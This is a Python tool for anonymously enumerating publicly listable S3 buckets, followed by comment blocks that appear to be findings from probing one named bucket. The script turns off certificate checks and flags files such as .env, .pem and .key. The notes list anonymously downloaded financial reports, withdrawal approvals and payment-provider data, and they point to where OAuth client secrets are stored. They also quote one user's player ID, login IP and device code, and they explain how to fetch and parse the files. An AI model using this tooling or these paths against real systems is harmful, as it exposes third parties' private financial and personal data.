#!/usr/bin/env python3
"""
匿名枚举「允许公开列举」的 S3 桶（AWS S3 / 兼容对象存储的 v1 ListObjects）
用法:
  python3 s3_anon_enum.py https://s3uscmpl.eaglepop.us [out_keys.txt]
特性:
  - 绕过本机系统代理（ProxyHandler({})），避免 CDN/边缘缓存污染判定
  - v1 list + marker 翻页（MaxKeys=1000），带 5 次指数退避重试与断点续跑
  - 输出前缀统计与敏感后缀清单
判据: HTTP 200 + <ListBucketResult><Name>桶名</Name> 即匿名可列举成立
"""
import os, ssl, sys, time, urllib.parse, urllib.request, xml.etree.ElementTree as ET
from collections import Counter

BASE = sys.argv[1].rstrip('/')
OUT = sys.argv[2] if len(sys.argv) > 2 else 's3_keys.txt'
NS = '{http://s3.amazonaws.com/doc/2006-03-01/}'
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
op = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                 urllib.request.HTTPSHandler(context=ctx))

keys = []
marker = ''
if os.path.exists(OUT):
    keys = open(OUT).read().split('\n')[:-1]
    marker = keys[-1] if keys else ''
    print(f'[resume] {len(keys)} keys, marker={marker!r}', file=sys.stderr)

pages = 0
while True:
    q = {'max-keys': '1000'}
    if marker:
        q['marker'] = marker
    url = BASE + '/?' + urllib.parse.urlencode(q)
    root = None
    for attempt in range(5):
        try:
            req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
            with op.open(req, timeout=40) as r:
                root = ET.fromstring(r.read())
            break
        except Exception as e:  # SSL 记录层错误 / 连接重置 / 超时
            print(f'  retry {attempt+1}: {e!r}', file=sys.stderr)
            time.sleep(2 * (attempt + 1))
    if root is None:
        print(f'FAILED at marker={marker!r}（已落盘 {len(keys)} keys，可重跑续传）', file=sys.stderr)
        break
    got = [k.text for k in root.iter(NS + 'Key')]
    with open(OUT, 'a') as f:
        f.write('\n'.join(got) + ('\n' if got else ''))
    keys += got
    pages += 1
    print(f'[{pages}] +{len(got)} (total {len(keys)})', file=sys.stderr)
    trunc = (root.findtext(NS + 'IsTruncated') or '').lower() == 'true'
    if not trunc or not got or pages > 2000:
        break
    marker = got[-1]

print(f'pages={pages} total={len(keys)}')
for p, n in Counter(k.split('/', 1)[0] for k in keys).most_common(20):
    print(f'{p}: {n}')
for suf in ('.zip', '.json', '.env', '.sql', '.bak', '.xml', '.pem', '.key', '.conf'):
    hit = [k for k in keys if k.lower().endswith(suf)]
    if hit:
        print(f'{suf}: {len(hit)}  e.g. {hit[:2]}')

# ---------------------------------------------------------------------------
# 本案实测快照（2026-11-11，task#83 / finding_id=749，仅供对照，勿当固定基线）
# 桶: us-cmpl-s3 (us-west-1)，入口: https://s3uscmpl.eaglepop.us/ 与
# https://us-cmpl-s3.s3.us-west-1.amazonaws.com/
# 枚举到 >=213,000 键（预算截断，未跑完）：
#   client 113,901 | backuptidbs 70,709 | agent 17,797 | channelPackage 2,885
#   belatra 2,192 | bog 1,882 | Oaks 1,413 | bg 1,213 | channelDomain 664
#   app-resource 230 | app 162(全 .zip) | bng 162 | blueprint 134
# 扩展名: jpg 103,122 | sst 70,621 | png 18,589 | jpeg 10,089 | json 1,929
#         apk 842 | pdf 771 | heic 323 | zip 163
# GetObject 抽样:
#   200 app-resource/10.json 76B {"api":"https://scslots.net","cdn":"https://s3uscmpl.eaglepop.us"}
#   200 app/appHotUpdateManage/10_25/assets.zip (application/zip)
#   200 channelDomain/conf/*.json (664 个，含 botId/googleClientId 等字段)
#   200 channelPackage/conf/1000.json {"redirectUrl":"https://vpbet1.com?c=...&fromWebapp=1"}
#   200 client/*.pdf 110KB / client/*.heic 151KB / agent/*.png
#   403 backuptidbs/{us,sg}/snapshot-*/**/*.sst <Code>AccessDenied</Code>
# 结论：ListBucket 全桶开放；GetObject 按前缀放行（媒体/配置/客户端上传可读，
#       TiDB 快照 SST 不可读）。列举结果本身即泄露备份快照时间、目录结构与文件规模。
# ---------------------------------------------------------------------------

# ---------------------------------------------------------------------------
# 补充实测（2026-11-11，task#83 / finding_id=751 与 task#85 / finding_id=757 合并）
# 同一桶在后续两轮扫描中新增确认的高价值前缀：
#   export/  约 11,000 个后台财务报表 XLSX（9,275 个「充值订单查询-*.xlsx」、
#     3 个「人工大额存取管理导出-*.xlsx」等），对象匿名可读（Range 请求 206，
#     body 以 PK\x03\x04 开头；解析列：审核单ID/申请时间/申请人/对象类型/对象ID/
#     币种/操作金额/玩家当前余额/场景类型/状态/审核人/更新时间）。
#   backuptidbs/  sg、us 两组 TiDB 每日快照，覆盖 2026-07-27 ~ 2026-08-06，
#     含 backupmeta / backupmeta.schema.000000002 与 70,621 个 *.sst。
#   边界（必须保留）：目录/键名可列举，但 backupmeta 与 *.sst 的 GetObject 均
#     403 AccessDenied（与上方 403 结论一致）；「可列举 ≠ 备份可下载」，
#     引用时不要写成全量 TiDB 备份泄露。
#   channelDomain/conf/ 下白标域 JSON 含 googleClientId/googleClientSecret；
#   channelPackage/apk/ 下 APK 及 .hash（md5/sha1）匿名可下。
# 高价值路径速查：
#   export/                          财务报表（充值订单、人工大额存取）
#   channelDomain/conf/<brand>.json  白标 OAuth / bot 配置
#   channelPackage/apk/<brand>_<channelId>.apk(.hash)
#   backuptidbs/{sg,us}/snapshot-*/  仅目录可读（backupmeta / *.sst 403）
# ---------------------------------------------------------------------------

# ---------------------------------------------------------------------------
# 补充实测（2026-11-11 20:06-20:08，task#85 / finding_id=760，export/ 前缀钻取）
# 工具：curl + Python urllib/zipfile；产物 /data/sessions/conv-2870/xl/ 与 export_keys.txt
# export/ 全量分页合计 27,988 个对象，按文件名分类：
#   提现审批 7,862 | 充值订单查询 9,275 | 玩家报表导出 3,559 | 玩家列表导出 918
#   账变记录导出 588 | 登录会话导出 6 | 支付渠道大数据报表-代付 / 支付成本大数据报表-代付 7
# 匿名下载与解析（全部 200，无需任何签名）：
#   提现审批-20261110084345_w6ei3i9z.xlsx     5,039B
#     表头：提现订单号|第三方订单号|玩家id|所属地区|所属渠道|兑换SC数量|需打款金额USD|
#           手续费|钱包币种|自动审核|自动打款|审核人
#     样本：2611051118590038711 | 1.0000248E8 | US | 59.0 | 59.0 | SC
#   登录会话导出-20260416173153_oh5bth75.xlsx 148,275B
#     表头：最近登录时间|创建时间|所属渠道|玩家ID|玩家昵称|登录IP|登录类型|版本号|
#           登录设备码|设备|设备类型|系统版本号|vip等级|会话状态
#     样本：2026-04-16 17:31:39|1697|1395837|VPbet4DsAMb|116.58.200.139|app-android|
#           1.25.13|064baee7a4e3d807|TECNO KM7|Android|15|4.0|活跃
#   支付渠道大数据报表-代付 / 支付成本大数据报表-代付
#     泄露代付供应商与量价：WIWIPAY 563 笔 57,948 USD、GOYEPAY_NEW_PAYPAL/VENMO/
#     DEBITCARD/CASH、wiwipayDebitCard、WIWIPAY_CHIME/ZELLE、GLOBALPAY_USD 及费率/成功金额
# 阴性对照：同桶 backuptidbs/* → 403 AccessDenied ⇒ 前缀级放行的配置错误，非整桶公开
# 解析要点：xlsx 是 zip，用 python zipfile 直接读 xl/worksheets/sheet1.xml 或 openpyxl，
#   不需要 Office；键名含中文必须 percent-encode（curl --data-urlencode --get 或 quote()）。
# ---------------------------------------------------------------------------
